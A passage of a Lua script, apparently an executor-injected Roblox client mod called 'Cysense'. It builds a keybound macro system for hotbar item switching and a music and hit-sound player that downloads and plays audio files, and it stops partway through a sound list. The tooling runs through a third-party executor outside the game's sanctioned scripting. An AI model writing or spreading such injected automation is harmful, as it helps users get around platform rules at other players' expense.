if not validAction(S.item, S.action) then return nil, "That action does not fit that item!" end
if S.item == S.after then return nil, "The item to switch to and the item to switch back to can't be the same!" end
if not findSlot(S.item) then return nil, "Put " .. nameOfKey(S.item) .. " in your hotbar first!" end
if not findSlot(S.after) then return nil, "Put " .. nameOfKey(S.after) .. " in your hotbar first!" end
for _, o in ipairs(S.macros) do
if o ~= exclude and o.item == S.item and o.action == S.action and o.after == S.after then
return nil, o.name .. " Already does this!"
end
end
return true
end

local function validateName(text, exclude)
text = trim(text)
if text == "" then return nil, "Type a name for the macro first!" end
if #text > MAX_NAME then return nil, "Macro names can be " .. MAX_NAME .. " characters max (it has to fit on the button)!" end
if text:find("[^%w _%-]") then return nil, "Use only letters, numbers, spaces, - and _ in the name." end
for _, o in ipairs(S.macros) do
if o ~= exclude and o.name:lower() == text:lower() then return nil, "A macro named " .. o.name .. " already exists!" end
end
return text
end

local function createMacro()
if #S.macros >= MAX_MACROS then notify("Macros", "Macro limit reached (" .. MAX_MACROS .. "). Delete one first.") return end
local ok, msg = validateBuild(nil)
if not ok then notify("Macros", msg) return end
local name, nameMsg = validateName(S.nameText, nil)
if not name then notify("Macros", nameMsg) return end
local m = {id = S.nextId, name = name, item = S.item, action = S.action, after = S.after, btnOn = false, locked = false}
S.nextId = S.nextId + 1
table.insert(S.macros, m)
buildButton(m, #S.macros)
K.applyButtons()
S.selectedId = m.id
S.nameText = ""
setEl(S.nameEl, "")
refreshMacroDropdown()
save()
notify("Macros", "Created " .. name)
end

local function overwriteMacro()
local m = selected()
if not m then notify("Macros", "Select a macro first!") return end
local ok, msg = validateBuild(m)
if not ok then notify("Macros", msg) return end
local typed = trim(S.nameText)
local newName = m.name
if typed ~= "" and typed ~= m.name then
local name, nameMsg = validateName(typed, m)
if not name then notify("Macros", nameMsg) return end
newName = name
end
m.item, m.action, m.after = S.item, S.action, S.after
if newName ~= m.name then
m.name = newName
if m.btn then m.btn.Text = newName end
S.nameText = ""
setEl(S.nameEl, "")
end
refreshMacroDropdown()
save()
notify("Macros", "Overwrote " .. m.name)
end

local function deleteMacro(m)
if not macroById(m.id) then return end
for i, o in ipairs(S.macros) do
if o == m then table.remove(S.macros, i) break end
end
K.floatReg["Macro#" .. m.id] = nil
if m.gui then pcall(function() m.gui:Destroy() end) end
if S.captureId == m.id then S.captureId = nil end
if S.selectedId == m.id then S.selectedId = nil end
refreshMacroDropdown()
save()
notify("Macros", "Deleted " .. m.name)
end

tab:Section({ Title = "Custom macros" })

S.onEl = tab:Toggle({
Title = "Turn macros on/off",
Desc = "Master switch. Off: macro keybinds and floating buttons do nothing.",
Default = S.on,
NoSave = true,
Callback = function(val)
val = val and true or false
if S.on == val then return end
S.on = val
if not val then S.captureId = nil end
for _, m in ipairs(S.macros) do applyButtonState(m) end
save()
end,
})

S.itemEl = tab:Dropdown({
Title = "Switch to hotbar item",
Desc = "The item the macro takes out first. Lists what is in your hotbar right now.",
Values = {NONE_ITEM},
Value = NONE_ITEM,
NoSave = true,
Callback = function(option)
if S.busy then return end
local key = keyFromLabel(option)
if key == S.item then return end
S.item = key
refreshActionDropdown()
end,
})

tab:Button({
Title = "Reset items dropdown",
Icon = "rotate-ccw",
Callback = function()
S.item = nil
S.busy = true
pcall(function() S.itemEl:Select(NONE_ITEM) end)
S.busy = false
refreshActionDropdown()
end,
})

tab:Button({
Title = "Refresh hotbar list",
Icon = "refresh-cw",
Callback = function()
pcall(refreshItemDropdowns, true)
end,
})

S.actionEl = tab:Dropdown({
Title = "Perform action",
Desc = "What the macro does with that item. Pick the item first.",
Values = {NONE_ACTION},
Value = NONE_ACTION,
NoSave = true,
Callback = function(option)
if S.busy then return end
if type(option) == "table" then option = option[1] end
if option == NONE_ACTION or type(option) ~= "string" then
S.action = nil
else
S.action = option
end
end,
})

tab:Button({
Title = "Reset action dropdown",
Icon = "rotate-ccw",
Callback = function()
S.action = nil
S.busy = true
pcall(function() S.actionEl:Select(NONE_ACTION) end)
S.busy = false
end,
})

S.afterEl = tab:Dropdown({
Title = "Switch to hotbar item after",
Desc = "The item the macro switches back to once the action is done.",
Values = {NONE_ITEM},
Value = NONE_ITEM,
NoSave = true,
Callback = function(option)
if S.busy then return end
local key = keyFromLabel(option)
if key == S.after then return end
S.after = key
end,
})

tab:Button({
Title = "Reset switch items dropdown",
Icon = "rotate-ccw",
Callback = function()
S.after = nil
S.busy = true
pcall(function() S.afterEl:Select(NONE_ITEM) end)
S.busy = false
end,
})

S.nameEl = tab:Input({
Title = "Name macro",
Desc = "Up to " .. MAX_NAME .. " characters, it is shown on the macro button. Overwrite renames the selected macro if this is filled.",
Placeholder = "Macro name",
Value = "",
NoSave = true,
Callback = function(text) S.nameText = tostring(text or "") end,
})

tab:Button({
Title = "Create macro",
Desc = "Saves the item, action and switch-back item above as a new macro.",
Icon = "plus",
Callback = createMacro,
})

S.macroEl = tab:Dropdown({
Title = "Select macro",
Desc = "The macro the buttons below act on.",
Values = {NONE_MACRO},
Value = NONE_MACRO,
NoSave = true,
Callback = function(option)
if S.busy then return end
if type(option) == "table" then option = option[1] end
local found
for _, m in ipairs(S.macros) do
if m.name == option then found = m break end
end
if not found or found.id == S.selectedId then return end
S.selectedId = found.id
syncSelected()
end,
})

local deleteConfirmUntil = 0
tab:Button({
Title = "Delete selected macro",
Desc = "Asks first.",
Icon = "trash-2",
Callback = function()
local m = selected()
if not m then notify("Macros", "Select a macro first!") return end
local shown = pcall(function()
Window:Dialog({
Title = "Delete " .. m.name .. "?",
Content = "The macro, its keybind and its floating button will be removed.",
Icon = "triangle-alert",
Buttons = {
{ Title = "No", Variant = "Secondary", Callback = function() end },
{ Title = "Yes", Variant = "Primary", Callback = function() deleteMacro(m) end },
},
})
end)
if shown then return end
if os.clock() < deleteConfirmUntil then
deleteConfirmUntil = 0
deleteMacro(m)
else
deleteConfirmUntil = os.clock() + 5
notify("Warning", "Press Delete selected macro again within 5 seconds to confirm")
end
end,
})

tab:Button({
Title = "Overwrite selected macro",
Desc = "Replaces the selected macro's item, action and switch-back item with the ones above.",
Icon = "save",
Callback = overwriteMacro,
})

S.keyEl = tab:Button({
Title = "Set selected macro keybind",
Desc = "Press here! Current: none",
Callback = function()
local m = selected()
if not m then notify("Macros", "Select a macro first!") return end
if not isPC() then notify("Macros", "Keybinds are only for PC! Use the macro button.") return end
S.captureId = m.id
S.captureStamp = os.clock()
local stamp = S.captureStamp
notify("Macros", "Press a key for " .. m.name .. " (Esc cancels, Backspace clears)")
task.delay(10, function()
if S.captureId == m.id and S.captureStamp == stamp then
S.captureId = nil
notify("Macros", "Keybind cancelled")
end
end)
end,
})

S.btnEl = tab:Toggle({
Title = "Selected macro button on/off",
Desc = "Shows a floating button for the selected macro. Needs macros on.",
Default = false,
NoSave = true,
Callback = function(val)
val = val and true or false
local m = selected()
if not m then
if val then
notify("Macros", "Select a macro first!")
setEl(S.btnEl, false)
end
return
end
if m.btnOn == val then return end
m.btnOn = val
if not val and m.locked then
m.locked = false
S.busy = true
setEl(S.lockEl, false)
S.busy = false
end
applyButtonState(m)
save()
end,
})

S.lockEl = tab:Toggle({
Title = "Lock selected macro button on/off",
Desc = "Pins the selected macro's button so taps never drag it. Needs its button on.",
Default = false,
NoSave = true,
Callback = function(val)
val = val and true or false
local m = selected()
if not m then
if val then
notify("Macros", "Select a macro first!")
setEl(S.lockEl, false)
end
return
end
if m.locked == val then return end
if val and not m.btnOn then
notify("Macros", "Turn the macro button on first!")
setEl(S.lockEl, false)
return
end
m.locked = val
save()
end,
})

-- ===== Keybinds =====
function K.macroKeyOwner(code)
for _, m in ipairs(S.macros) do
if m.key == code then return m.name end
end
return nil
end

track(UserInputService.InputBegan:Connect(function(input, processed)
if input.UserInputType ~= Enum.UserInputType.Keyboard then return end
if UserInputService:GetFocusedTextBox() then return end
local code = input.KeyCode
if S.captureId then
local m = macroById(S.captureId)
if not m then S.captureId = nil return end
if code == Enum.KeyCode.Unknown then return end
if code == Enum.KeyCode.Escape then
S.captureId = nil
notify("Macros", "Keybind cancelled")
return
end
if code == Enum.KeyCode.Backspace then
m.key = nil
S.captureId = nil
updateKeyLabel()
save()
notify("Macros", "Keybind cleared for " .. m.name)
return
end
if RESERVED[code] then
notify("Macros", "That key is used by the game! Press another key.")
return
end
for _, o in ipairs(S.macros) do
if o ~= m and o.key == code then
notify("Macros", "That key is already used for " .. o.name .. "! Press another key.")
return
end
end
for _, k in pairs(K.keys) do
if k == code then
notify("Macros", "That key is already used by another Cysense keybind! Press another key.")
return
end
end
m.key = code
S.captureId = nil
updateKeyLabel()
save()
notify("Macros", "Keybind for " .. m.name .. " set to " .. code.Name)
return
end
if processed or not S.on then return end
for _, m in ipairs(S.macros) do
if m.key == code then
task.spawn(runMacro, m.id)
break
end
end
end))

-- ===== Init =====
for index, m in ipairs(S.macros) do buildButton(m, index) end
K.applyButtons()
refreshMacroDropdown()
refreshItemDropdowns(true)

do
-- [PERF] the WindUI dropdown rebuild takes seconds and froze the game. The hotbar check stays cheap and runs every pass,
-- the rebuild only runs when the hotbar has settled, nothing else is running, the Cysense window is not hidden,
-- and enough time passed since the last rebuild.
local acc = 0
local lastSeen, lastDiffLog = nil, -100
local lastRebuildAt, lastRebuildMs = -100, 0
-- true only when the window is confirmed open; an unreadable state counts as closed, the Refresh hotbar list button still works
local function windowState()
local opened, mainVisible
pcall(function() if type(Window.Opened) == "boolean" then opened = Window.Opened end end)
pcall(function()
local main = Window.UIElements and Window.UIElements.Main
if main and type(main.Visible) == "boolean" then mainVisible = main.Visible end
end)
return opened, mainVisible
end
local function windowVisible()
local opened, mainVisible = windowState()
if opened ~= nil then return opened end
if mainVisible ~= nil then return mainVisible end
return false
end
do
local opened, mainVisible = windowState()
Log("INFO", "window state probe: Opened=" .. tostring(opened) .. " Main.Visible=" .. tostring(mainVisible))
end
track(RunService.Heartbeat:Connect(function(dt)
if not S.alive then return end
acc = acc + dt
if acc < 0.4 then return end
acc = 0
local parts = {}
for i = 1, 9 do parts[i] = tostring(keyOf(hotbarAt(i)) or "-") end
local sig = table.concat(parts, "|")
if sig == S.hotbarSig then
lastSeen = sig
return
end
local now = os.clock()
if now - lastDiffLog > 1 then
lastDiffLog = now
local wOpened, wMain = windowState()
Log("INFO", "macro hotbar list changed: " .. tostring(S.hotbarSig) .. " -> " .. sig .. " | window Opened=" .. tostring(wOpened) .. " Main.Visible=" .. tostring(wMain))
end
if sig ~= lastSeen then
lastSeen = sig
return
end
if K.sideJob() or not windowVisible() then return end
if now - lastRebuildAt < math.max(3, lastRebuildMs / 1000 * 6) then return end
local t0 = os.clock()
pcall(refreshItemDropdowns, false)
lastRebuildMs = (os.clock() - t0) * 1000
lastRebuildAt = os.clock()
K.profAdd("macro dropdown refresh", lastRebuildMs)
if lastRebuildMs > 100 then Log("WARN", string.format("macro dropdown rebuild took %.0f ms", lastRebuildMs)) end
end))
end

K.macroUnload = function()
S.alive = false
S.captureId = nil
pcall(Input.setVirtual, "use", false)
pcall(Input.setVirtual, "attack", false)
for _, m in ipairs(S.macros) do
K.floatReg["Macro#" .. m.id] = nil
if m.gui then pcall(function() m.gui:Destroy() end) end
end
end
end)
if K.macroOk then
Log("INFO", "feature registered: Macros")
else
Log("ERROR", "macros failed: " .. tostring(K.macroErr))
end


K.refreshCarts()

K.slOk, K.slErr = pcall(function()
local SoundServiceRef = game:GetService("SoundService")
local EXTENSIONS = {mp3 = true, ogg = true}
local HIT_MAX_LENGTH = 4
local PROBE_TIMEOUT = 3
local L = {
alive = true, scanning = false, ready = false, problem = nil,
songs = {}, hits = {}, songByName = {}, hitByName = {},
listeners = {}, hitMax = HIT_MAX_LENGTH,
noneSong = "No songs found", noneHit = "No hit sounds found",
}
K.songLib = L
pcall(function()
for _, object in ipairs(SoundServiceRef:GetChildren()) do
if object.Name == "CysenseSongProbe" then object:Destroy() end
end
end)
local function fileNameOf(path)
return (tostring(path):gsub("\\", "/"):match("([^/]+)$"))
end
local function listSongFolder()
local names, ignored = {}, 0
if type(listfiles) ~= "function" then return names, ignored, "This executor cannot list files" end
pcall(EnsureFolder, SONG_FOLDER)
local ok, files = pcall(listfiles, SONG_FOLDER)
if not ok or type(files) ~= "table" then return names, ignored, "The song folder could not be read" end
for _, path in ipairs(files) do
local file = fileNameOf(path)
local ext = file and file:match("%.(%w+)$")
if ext and not IsFolder(path) then
if EXTENSIONS[ext:lower()] then table.insert(names, file) else ignored = ignored + 1 end
end
end
table.sort(names, function(a, b)
local la, lb = a:lower(), b:lower()
if la == lb then return a < b end
return la < lb
end)
return names, ignored, nil
end
local function probeLength(file)
local assetFn = getcustomasset or getsynasset
if type(assetFn) ~= "function" then return nil end
local okAsset, asset = pcall(assetFn, SONG_FOLDER .. "/" .. file)
if not okAsset or type(asset) ~= "string" or asset == "" then return nil end
local okSnd, snd = pcall(function()
local probe = Instance.new("Sound")
probe.Name = "CysenseSongProbe"
probe.Volume = 0
probe.Looped = false
probe.SoundId = asset
probe.Parent = SoundServiceRef
return probe
end)
if not okSnd or not snd then return nil end
local t0 = os.clock()
while L.alive and not (snd.IsLoaded and snd.TimeLength > 0) and os.clock() - t0 < PROBE_TIMEOUT do
task.wait(0.03)
end
local length = nil
if snd.IsLoaded and snd.TimeLength > 0 then length = snd.TimeLength end
pcall(function() snd:Destroy() end)
return length
end
local function indexList(list)
local count, by = {}, {}
for _, entry in ipairs(list) do count[entry.display] = (count[entry.display] or 0) + 1 end
for _, entry in ipairs(list) do
if count[entry.display] > 1 then entry.display = entry.file end
by[entry.display] = entry
end
return by
end
function L.scan(announce)
if L.scanning then
if announce then pcall(K.notifyFn, "Soundify", "Already scanning the folder") end
return
end
L.scanning = true
task.spawn(function()
local ok, err = pcall(function()
local names, ignored, problem = listSongFolder()
local songs, hits, unreadable = {}, {}, 0
for _, file in ipairs(names) do
if not L.alive then return end
local length = probeLength(file)
if length then
local entry = {
file = file,
display = (file:gsub("%.%w+$", "")),
path = SONG_FOLDER .. "/" .. file,
length = length,
}
if length <= HIT_MAX_LENGTH then table.insert(hits, entry) else table.insert(songs, entry) end
else
unreadable = unreadable + 1
end
end
if not L.alive then return end
L.songs, L.hits = songs, hits
L.songByName, L.hitByName = indexList(songs), indexList(hits)
L.problem = problem
L.ready = true
for _, fn in ipairs(L.listeners) do pcall(fn) end
local text = problem or (#songs .. " songs and " .. #hits .. " hit sounds found")
if not problem then
if unreadable > 0 then text = text .. ", " .. unreadable .. " could not be read" end
if ignored > 0 then text = text .. ", " .. ignored .. " skipped (only .mp3 and .ogg work)" end
end
Log("INFO", "song folder: " .. text)
if announce then pcall(K.notifyFn, "Soundify", text) end
end)
L.scanning = false
if not ok then Log("WARN", "song folder scan failed: " .. tostring(err)) end
end)
end
function L.onChange(fn)
table.insert(L.listeners, fn)
if L.ready then pcall(fn) end
end
function L.songNames()
local names = {}
for _, entry in ipairs(L.songs) do table.insert(names, entry.display) end
if #names == 0 then names[1] = L.noneSong end
return names
end
function L.hitNames()
local names = {}
for _, entry in ipairs(L.hits) do table.insert(names, entry.display) end
if #names == 0 then names[1] = L.noneHit end
return names
end
function L.asset(entry)
local assetFn = getcustomasset or getsynasset
if type(assetFn) ~= "function" or not IsFile(entry.path) then return nil end
local ok, asset = pcall(assetFn, entry.path)
if ok and type(asset) == "string" and asset ~= "" then return asset end
return nil
end
function K.songLibUnload()
L.alive = false
end
Log("INFO", "song library ready")
end)
if not K.slOk then Log("ERROR", "song library failed: " .. tostring(K.slErr)) end

K.sfOk, K.sfErr = pcall(function()
local SoundServiceRef = game:GetService("SoundService")
local MarketplaceService = game:GetService("MarketplaceService")
local LogService = game:GetService("LogService")
local SONG_VOLUME = 1
local LOAD_TIMEOUT = 10
local WATCHDOG_TIMEOUT = 45
local SONGS = {
{name = "Wemmbu", file = "Wemmbu.mp3"},
{name = "FlameFrags", file = "FlameFrags.mp3"},
{name = "ParrotX2", file = "ParrotX2.mp3"},
{name = "Spokeishere", file = "Spokeishere.mp3"},
}
local songByName, songNames = {}, {}
for _, song in ipairs(SONGS) do
songByName[song.name] = song
table.insert(songNames, song.name)
end
local function newEntry()
return {tok = 0, loading = false, sound = nil, label = "", err = nil, last = nil, loadStart = 0, el = nil}
end
local S = {on = false, alive = true, selected = SONGS[1].name, customText = "", sel = newEntry(), cus = newEntry(), ws = newEntry(), wsSelected = nil, wsWanted = false, wsBusy = false}
local function say(text)
pcall(function() K.notifyFn("Soundify", text) end)
end
local function fmtTime(t)
t = math.max(0, math.floor(tonumber(t) or 0))
return string.format("%d:%02d", math.floor(t / 60), t % 60)
end
local function isActive(e)
return e.loading or e.sound ~= nil
end
local function clearEntry(e, err)
e.tok = e.tok + 1
e.loading = false
local snd = e.sound
e.sound = nil
e.err = err
if snd then
pcall(function() snd:Stop() end)
pcall(function() snd:Destroy() end)
end
end
local function failEntry(e, tok, text)
if e.tok ~= tok then return end
clearEntry(e, text)
say(text)
end
local function failText(code)
if code then return "Failed to play, error " .. tostring(code) end
return "Failed to play"
end
local function makeSound(assetId)
local snd = Instance.new("Sound")
snd.Name = "CysenseSoundify"
snd.Volume = SONG_VOLUME
snd.Looped = false
snd.SoundId = assetId
snd.Parent = SoundServiceRef
return snd
end
local function httpGet(url)
local req = request or http_request
if type(req) == "function" then
local ok, res = pcall(req, {Url = url, Method = "GET"})
if ok and type(res) == "table" and tonumber(res.StatusCode) == 200 and type(res.Body) == "string" then
return res.Body
end
end
local ok, body = pcall(function() return game:HttpGet(url) end)
if ok and type(body) == "string" then return body end
return nil
end
local function validMp3(data)
if type(data) ~= "string" or #data < 1000 then return false end
if data:sub(1, 3) == "ID3" then return true end
return data:byte(1) == 255 and (data:byte(2) or 0) >= 224
end
local function ensureSongAsset(file)
local assetFn = getcustomasset or getsynasset
if type(assetFn) ~= "function" or type(writefile) ~= "function" or type(readfile) ~= "function" then
error("executor")
end
pcall(EnsureFolder, ROOT_FOLDER)
pcall(EnsureFolder, ASSET_FOLDER)
local path = ASSET_FOLDER .. "/" .. file
local have = false
if IsFile(path) then
local ok, data = pcall(readfile, path)
have = ok and validMp3(data)
end
if not have then
local data = httpGet(BASE_URL .. file)
if not validMp3(data) then error("download") end
writefile(path, data)
end
local ok, asset = pcall(assetFn, path)
if not ok or type(asset) ~= "string" or asset == "" then error("asset") end
return asset
end
local function parseId(text)
local s = tostring(text or ""):lower():gsub("%s+", "")
local fromLink = s:match("id=(%d+)")
if fromLink then s = fromLink end
s = (s:gsub("^rbxassetid://", ""))
if not s:match("^%d+$") or #s > 19 then return nil end
return s
end
local function attachEnd(e, snd)
snd.Ended:Connect(function()
if e.sound == snd then
clearEntry(e, nil)
if e.onEnd then pcall(e.onEnd) end
end
end)
end
local function statusText(e)
if e.err then return e.err end
if e.loading then return "Loading " .. e.label end
local snd = e.sound
if snd then return e.label .. " " .. fmtTime(snd.TimePosition) .. " / " .. fmtTime(snd.TimeLength) end
if e.idle then return e.idle() end
return "Not playing"
end
local function playSelected()
if not S.on then say("Turn on the Music Player first") return end
if isActive(S.cus) then say("Stop the custom song first") return end
if isActive(S.ws) then say("Turn off the custom workspace song first") return end
local song = songByName[S.selected]
if not song then return end
local e = S.sel
clearEntry(e, nil)
e.label = song.name
e.loading = true
e.loadStart = os.clock()
local tok = e.tok
task.spawn(function()
local ok, asset = pcall(ensureSongAsset, song.file)
if tok ~= e.tok then return end
if not ok then failEntry(e, tok, "Failed to play") return end
local okSnd, snd = pcall(makeSound, asset)
if not okSnd or not snd then failEntry(e, tok, "Failed to play") return end
e.sound = snd
local t0 = os.clock()
while tok == e.tok and not (snd.IsLoaded and snd.TimeLength > 0) and os.clock() - t0 < LOAD_TIMEOUT do
task.wait(0.05)
end
if tok ~= e.tok then return end
if not (snd.IsLoaded and snd.TimeLength > 0) then failEntry(e, tok, "Failed to play") return end
e.loading = false
attachEnd(e, snd)
snd:Play()
end)
end
local function playCustom()
if not S.on then say("Turn on the Music Player first") return end
if isActive(S.sel) then say("Stop the selected song first") return end
if isActive(S.ws) then say("Turn off the custom workspace song first") return end
local e = S.cus
clearEntry(e, nil)
local id = parseId(S.customText)
if not id then
e.err = "Invalid"
say("Invalid")
return
end
e.label = id
e.loading = true
e.loadStart = os.clock()
local tok = e.tok
task.spawn(function()
local okInfo, info = pcall(function() return MarketplaceService:GetProductInfo(tonumber(id)) end)
if tok ~= e.tok then return end
if okInfo and type(info) == "table" then
if info.AssetTypeId and info.AssetTypeId ~= 3 then failEntry(e, tok, "Invalid") return end
if type(info.Name) == "string" and info.Name ~= "" then
e.label = #info.Name > 28 and (info.Name:sub(1, 28) .. "...") or info.Name
end
elseif not okInfo then
local code = tostring(info):match("HTTP (%d+)")
if code then failEntry(e, tok, failText(code)) return end
end
local code, failed = nil, false
local conn = LogService.MessageOut:Connect(function(msg)
if type(msg) == "string" and msg:find("Failed to load sound", 1, true) and msg:find(id, 1, true) then
failed = true
code = msg:match("HTTP (%d+)") or (msg:find("not trusted", 1, true) and "403") or nil
end
end)
local okSnd, snd = pcall(makeSound, "rbxassetid://" .. id)
if not okSnd or not snd then
conn:Disconnect()
failEntry(e, tok, "Failed to play")
return
end
e.sound = snd
local t0 = os.clock()
while tok == e.tok and not failed and not (snd.IsLoaded and snd.TimeLength > 0) and os.clock() - t0 < LOAD_TIMEOUT do
task.wait(0.05)
end
conn:Disconnect()
if tok ~= e.tok then return end
if failed or not (snd.IsLoaded and snd.TimeLength > 0) then failEntry(e, tok, failText(code)) return end
e.loading = false
attachEnd(e, snd)
snd:Play()
end)
end
local function stopSelected()
clearEntry(S.sel, nil)
end
local function stopCustom()
clearEntry(S.cus, nil)
end
local wsToggle
local function wsIdleText()
local lib = K.songLib
if not lib then return "Song folder unavailable" end
if not lib.ready then return "Scanning folder..." end
if lib.problem then return lib.problem end
if #lib.songs == 0 then return "No songs in Custom soundify songs" end
return "Not playing"
end
S.ws.idle = wsIdleText
local function wsTurnOff()
S.wsWanted = false
if wsToggle then pcall(function() wsToggle:Set(false) end) end
end
S.ws.onEnd = wsTurnOff
local function wsFail(tok, text)
if S.ws.tok ~= tok then return end
clearEntry(S.ws, text)
say(text)
wsTurnOff()
end
local function playWorkspace()
local lib = K.songLib
if not S.on then say("Turn on the Music Player first") wsTurnOff() return end
if isActive(S.sel) then say("Stop the selected song first") wsTurnOff() return end
if isActive(S.cus) then say("Stop the custom song first") wsTurnOff() return end
local e = S.ws
clearEntry(e, nil)
e.label = S.wsSelected or "Workspace song"
e.loading = true
e.loadStart = os.clock()
local tok = e.tok
task.spawn(function()
local t0 = os.clock()
while tok == e.tok and lib and not lib.ready and os.clock() - t0 < 20 do task.wait(0.1) end
if tok ~= e.tok then return end
local entry = lib and S.wsSelected and lib.songByName[S.wsSelected] or nil
if not entry then
wsFail(tok, (lib and lib.ready and #lib.songs == 0) and "No songs in the folder" or "Select a song first")
return
end
e.label = entry.display
local asset = lib.asset(entry)
if not asset then wsFail(tok, "Song file not found") return end
local okSnd, snd = pcall(makeSound, asset)
if not okSnd or not snd then wsFail(tok, "Failed to play") return end
e.sound = snd
local t1 = os.clock()
while tok == e.tok and not (snd.IsLoaded and snd.TimeLength > 0) and os.clock() - t1 < LOAD_TIMEOUT do
task.wait(0.05)
end
if tok ~= e.tok then return end
if not (snd.IsLoaded and snd.TimeLength > 0) then wsFail(tok, "Failed to play") return end
if snd.TimeLength <= lib.hitMax then
wsFail(tok, "That file is a hit sound (" .. lib.hitMax .. " seconds or less)")
return
end
e.loading = false
attachEnd(e, snd)
snd:Play()
end)
end
pcall(function()
for _, object in ipairs(SoundServiceRef:GetChildren()) do
if object.Name == "CysenseSoundify" then object:Destroy() end
end
end)
local tab = K.soundifyTab
tab:Section({Title = "Music Player"})
tab:Toggle({
Title = "Music Player",
Desc = "Turns the music player on or off. Turning it off stops all music.",
Default = false,
Callback = function(state)
S.on = state == true
if not S.on then
clearEntry(S.sel, nil)
clearEntry(S.cus, nil)
clearEntry(S.ws, nil)
if S.wsWanted then wsTurnOff() end
end
end,
})
tab:Section({Title = "Unstable Theme Songs"})
tab:Dropdown({
Title = "Theme Song",
Desc = "The built-in song to play.",
Values = songNames,
Value = SONGS[1].name,
Callback = function(option)
if type(option) == "table" then option = option[1] end
if option and songByName[option] then S.selected = option end
end,
})
tab:Button({Title = "Play Selected Song", Icon = "play", Callback = function() pcall(playSelected) end})
tab:Button({Title = "Stop Selected Song", Icon = "square", Callback = function() pcall(stopSelected) end})
S.sel.el = tab:Paragraph({Title = "Selected Song Status", Desc = "Not playing"})
tab:Section({Title = "Custom Songs"})
tab:Input({
Title = "Custom Song ID",
Desc = "The audio ID of the song.",
Placeholder = "Audio ID",
Value = "",
Callback = function(text) S.customText = tostring(text or "") end,
})
tab:Button({Title = "Play Custom Song", Icon = "play", Callback = function() pcall(playCustom) end})
tab:Button({Title = "Stop Custom Songs", Icon = "square", Callback = function() pcall(stopCustom) end})
S.cus.el = tab:Paragraph({Title = "Custom Song Status", Desc = "Not playing"})
tab:Section({Title = "Workspace Songs"})
wsToggle = tab:Toggle({
Title = "Custom Workspace Song",
Desc = "Plays the selected song from the Custom soundify songs folder. Needs the Music Player on.",
Default = false,
NoSave = true,
Callback = function(state)
if state == true then
S.wsWanted = true
playWorkspace()
else
S.wsWanted = false
if isActive(S.ws) then clearEntry(S.ws, nil) end
end
end,
})
local function wsValues()
local lib = K.songLib
if lib then return lib.songNames() end
return {"No songs found"}
end
S.wsDropdown = tab:Dropdown({
Title = "Select Workspace Song",
Desc = "Every song in the Custom soundify songs folder. Files of 4 seconds or less are hit sounds and are not listed here.",
Values = wsValues(),
Value = wsValues()[1],
Callback = function(option)
if type(option) == "table" then option = option[1] end
if S.wsBusy or type(option) ~= "string" then return end
local lib = K.songLib
if lib and option == lib.noneSong then option = nil end
if option == S.wsSelected then return end
S.wsSelected = option
if S.wsWanted and S.on then playWorkspace() end
end,
})
S.ws.el = tab:Paragraph({Title = "Custom Workspace Song Status", Desc = "Not playing"})
tab:Button({
Title = "Rescan Song Folder",
Desc = "Reloads the file list after you add or remove songs.",
Icon = "refresh-cw",
Callback = function()
if K.songLib then K.songLib.scan(true) end
end,
})
if K.songLib then
K.songLib.onChange(function()
local lib = K.songLib
S.wsBusy = true
pcall(function() S.wsDropdown:Refresh(lib.songNames()) end)
if not (S.wsSelected and lib.songByName[S.wsSelected]) then
S.wsSelected = lib.songs[1] and lib.songs[1].display or nil
end
pcall(function() S.wsDropdown:Select(S.wsSelected or lib.noneSong) end)
S.wsBusy = false
end)
end
task.spawn(function()
while S.alive do
for _, e in ipairs({S.sel, S.cus, S.ws}) do
pcall(function()
if e.loading and os.clock() - e.loadStart > WATCHDOG_TIMEOUT then
local text = "Failed to play"
clearEntry(e, text)
say(text)
end
if e.sound and not e.sound.Parent then clearEntry(e, nil) end
local text = statusText(e)
if text ~= e.last then
e.last = text
if e.el then e.el:SetDesc(text) end
end
end)
end
task.wait(0.25)
end
end)
function K.soundifyUnload()
S.alive = false
clearEntry(S.sel, nil)
clearEntry(S.cus, nil)
clearEntry(S.ws, nil)
end
Log("INFO", "soundify ready")
end)
if not K.sfOk then Log("ERROR", "soundify failed: " .. tostring(K.sfErr)) end
K.sfhOk, K.sfhErr = pcall(function()
local SoundServiceRef = game:GetService("SoundService")
local MarketplaceService = game:GetService("MarketplaceService")
local LogService = game:GetService("LogService")
local HIT_VOLUME = 1
local MAX_CUSTOM_LENGTH = 4
local LOAD_TIMEOUT = 10
local ATTACK_WINDOW = 1
local RANGED_WINDOW = 5
local RANGED_CONE = 12
local MIN_GAP = 0.08
local HITSOUNDS = {
["Rust Headshot"]      = "rbxassetid://138750331387064",
["Neverlose"]          = "rbxassetid://110168723447153",
["Bubble"]             = "rbxassetid://6534947588",
["Laser"]              = "rbxassetid://7837461331",
["Steve"]              = "rbxassetid://4965083997",
["Call of Duty"]       = "rbxassetid://5952120301",
["Bat"]                = "rbxassetid://3333907347",
["TF2 Critical"]       = "rbxassetid://296102734",
["Saber"]              = "rbxassetid://8415678813",
["Bameware"]           = "rbxassetid://3124331820",
["Money"]              = "rbxassetid://13956013041",
["Notif"]              = "rbxassetid://6696469190",
["Shutter"]            = "rbxassetid://10066921516",
["RIFK7"]              = "rbxassetid://9102080552",
["LazerBeam"]          = "rbxassetid://130791043",
["WindowsXPError"]     = "rbxassetid://160715357",
["TF2Hitsound"]        = "rbxassetid://3455144981",
["TF2Bat"]             = "rbxassetid://3333907347",
["BowHit"]             = "rbxassetid://1053296915",
["Bow"]                = "rbxassetid://3442683707",
["OSU"]                = "rbxassetid://7147454322",
["OneNN"]              = "rbxassetid://7349055654",
["Rust"]               = "rbxassetid://6565371338",
["TF2Pan"]             = "rbxassetid://3431749479",
["Mario"]              = "rbxassetid://5709456554",
["Bell"]               = "rbxassetid://6534947240",
["Pick"]               = "rbxassetid://1347140027",
["Pop"]                = "rbxassetid://198598793",
["Sans"]               = "rbxassetid://3188795283",
["Fart"]               = "rbxassetid://130833677",
["Big"]                = "rbxassetid://5332005053",
["Vine"]               = "rbxassetid://5332680810",
["Bruh"]               = "rbxassetid://4578740568",
["Skeet"]              = "rbxassetid://5633695679",
["Fatality"]           = "rbxassetid://6534947869",
["Bonk"]               = "rbxassetid://5766898159",
["Minecraft"]          = "rbxassetid://5869422451",
["Gamesense"]          = "rbxassetid://4817809188",
["Bamboo"]             = "rbxassetid://3769434519",
["Crowbar"]            = "rbxassetid://546410481",
["Weeb"]               = "rbxassetid://6442965016",
["Beep"]               = "rbxassetid://8177256015",
["Bambi"]              = "rbxassetid://8437203821",
["Stone"]              = "rbxassetid://3581383408",
["Old Fatality"]       = "rbxassetid://6607142036",
["Click"]              = "rbxassetid://8053704437",
["Ding"]               = "rbxassetid://7149516994",
